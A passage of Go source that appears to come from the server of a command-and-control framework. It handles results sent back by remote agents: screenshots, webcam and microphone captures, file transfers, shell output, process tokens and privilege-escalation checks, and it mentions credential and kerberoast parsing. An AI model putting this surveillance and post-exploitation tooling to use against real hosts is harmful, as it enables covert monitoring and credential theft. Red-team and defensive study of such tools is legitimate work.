			task.Result, fileChunkErr = s.persistFileChunk(uuid, task, r, "upload", "File chunk saved")
		case r.Type == "download" && r.Output != "" && (r.Offset > 0 || task.Offset > 0 || r.Size > 0):
			fileChunkHandled = true
			task.Result, fileChunkErr = s.persistFileChunk(uuid, task, r, "download", "Download chunk saved")
		}
		if fileChunkErr != nil {
			return fmt.Errorf("persist file chunk for task %d: %w", task.ID, fileChunkErr)
		}

		// Compute the final state now, but do not claim it until the complete
		// encrypted result row can be written. Chunked transfers may deliver
		// many final-shaped results; the conditional commit remains the single
		// first-final-wins guard and owns the pending-slot release.
		finalStatus := "completed"
		if r.Error != "" || fileChunkErr != nil {
			finalStatus = "failed"
		}
		if r.SHA256 != "" {
			task.ResultSHA256 = r.SHA256
		}
		if r.Mtime > 0 {
			task.ResultModTime = r.Mtime
		}
		if r.Error != "" {
			task.Error = r.Error
		} else if fileChunkErr != nil {
			task.Error = fileChunkErr.Error()
			task.Result = ""
		}
		task.UpdatedAt = now

		if r.Type == "screen_stream_start" || r.Type == "screen_stream_stop" {
			task.Result = "processed"
		}

		// Silent task types: save result for polling but skip WebSocket broadcast.
		isSilent := r.Type == "ls"

		if (r.Type == "screenshot" || r.Type == "screenshot_window") && r.Output != "" {
			slog.Info("Processing screenshot result", "agent_id", uuid, "task_id", r.TaskID)
			// Explicit operator captures are durable even while live monitoring is
			// active. Continuous screen_frame messages remain memory-only, so this
			// does not turn a live stream into unbounded disk retention.
			task.Result = r.Output
			if err := s.saveScreenshot(s.rawDataDir(), uuid, task.ID, r.Output); err != nil {
				return fmt.Errorf("persist screenshot for task %d: %w", task.ID, err)
			}
		} else if r.Type == "file_thumb" && r.Output != "" {
			// Thumbnail bytes are written to data/thumbs and replaced with an
			// opaque id in the task result; task rows must not become an
			// alternate unbounded image store.
			task.Result = s.storeFileThumbs(uuid, r.Output)
		} else if !fileChunkHandled {
			task.Result = decodeTaskResult(r.Type, r.Encoding, r.Output)
		}

		// Enforce the max result size BEFORE any downstream parsing or
		// processing. A compromised agent could otherwise stream a multi-MB
		// blob through the regex-backed credential/kerberoast parsers below
		// before the size guard fires (previously applied only at save time).
		if r.Type != "screenshot" && r.Type != "webcam" && r.Type != "mic" && len(task.Result) > MaxResultSize {
			task.Result = truncateString(task.Result, MaxResultSize)
		}

		// Format token_list_procs results into a readable table
		if r.Type == "token_list_procs" && task.Result != "" {
			task.Result = FormatTokenProcsFromJSON(task.Result)
		}
		if r.Type == task.Type && task.Type == "privesc_check" && task.Result != "" {
			task.Result = formatPrivescStructuredResult(task.Result)
		}

		// Result size cap is enforced before parsing (see above); screenshots
		// are exempt from the cap.
		// Encrypt Result/Error at rest (H3): build a DB copy so the in-memory
		// `task` stays plaintext for the WebSocket broadcast and task callback
		// below, while only the persisted ciphertext differs.
		if r.ResultID != "" {
			task.LastResultID = r.ResultID
		}
		dbTask := *task
		dbTask.Status = finalStatus
		if err := s.encryptTaskFieldsOrBlank(&dbTask); err != nil {
			return fmt.Errorf("encrypt task %d result: %w", task.ID, err)
		}
		committed, err := s.commitTaskResult(task, dbTask, now)
		if err != nil {
			return fmt.Errorf("save task %d result: %w", task.ID, err)
		}
		if !committed {
			slog.Debug("Duplicate terminal result dropped (finality commit)", "agent_id", uuid, "task_id", r.TaskID, "rid", r.ResultID)
			s.markResultCommitted(uuid, r)
			continue
		}
		s.markResultCommitted(uuid, r)

		s.afterTaskResultCommit(agent, task, r, now, fileChunkErr == nil)
		if (r.Type == "screenshot" || r.Type == "screenshot_window") && r.Output != "" && s.IsScreenMonitoring(uuid) {
			s.BroadcastScreenshot(uuid, r.Output)
		}
		if r.Type == "screen_stream_start" && task.Status == "failed" {
			s.BroadcastScreenMonitorError(uuid, task.Error)
		}
		if !isSilent {
			s.broadcastTaskUpdate(uuid, *task)
		}

		if (r.Type == "shell" || r.Type == "ps") && (r.Output != "" || r.Error != "" || task.Command != "") {
			cmdStr := task.Command
			if cmdStr == "" {
				cmdStr = r.Type
			}
			resultStr := r.Output
			if r.Encoding == "base64" && r.Output != "" {
				if decoded, err := base64.StdEncoding.DecodeString(r.Output); err == nil {
					resultStr = string(decoded)
				}
			}
			if r.Error != "" {
				resultStr = "ERROR: " + r.Error
			}
			if len(resultStr) > AuditLogResultMaxLen {
				resultStr = resultStr[:AuditLogResultMaxLen] + "..."
			}
			details := fmt.Sprintf("cmd: %s | result: %s", cmdStr, resultStr)
			if len(details) > AuditLogDetailsMaxLen {
				details = details[:AuditLogDetailsMaxLen] + "..."
			}
			pendingAudit = append(pendingAudit, auditEntry{action: "command_result", resource: "agent", agentID: uuid, details: details, success: r.Error == ""})
		}
	}
	return nil
}

func (s *Server) processTaskAcknowledgements(agentID string, taskIDs []uint, now time.Time) error {
	if len(taskIDs) == 0 {
		return nil

	}
	unique := make([]uint, 0, len(taskIDs))
	seen := make(map[uint]struct{}, len(taskIDs))
	for _, taskID := range taskIDs {
		if taskID == 0 {
			continue
		}
		if _, ok := seen[taskID]; ok {
			continue
		}
		seen[taskID] = struct{}{}
		unique = append(unique, taskID)
	}
	if len(unique) == 0 {
		return nil
	}
	if err := s.withBusyRetryDB("ack", func() *gorm.DB {
		return s.db.Model(&db.Task{}).
			Where("id IN ? AND agent_id = ? AND status = ? AND acknowledged_at IS NULL", unique, agentID, "running").
			Update("acknowledged_at", now)
	}).Error; err != nil {
		slog.Error("Failed to acknowledge agent tasks", "agent_id", agentID, "count", len(unique), "error", err)
		return err
	}
	return nil
}

// decrementPendingTasks releases one slot of the per-agent pending-task
// counter. Kept as a thin alias of decPendingTasks (task_dispatch.go) so
// beacon and relay paths share one delete-at-zero implementation.
func (s *Server) decrementPendingTasks(agentID string) {
	s.decPendingTasks(agentID)
}
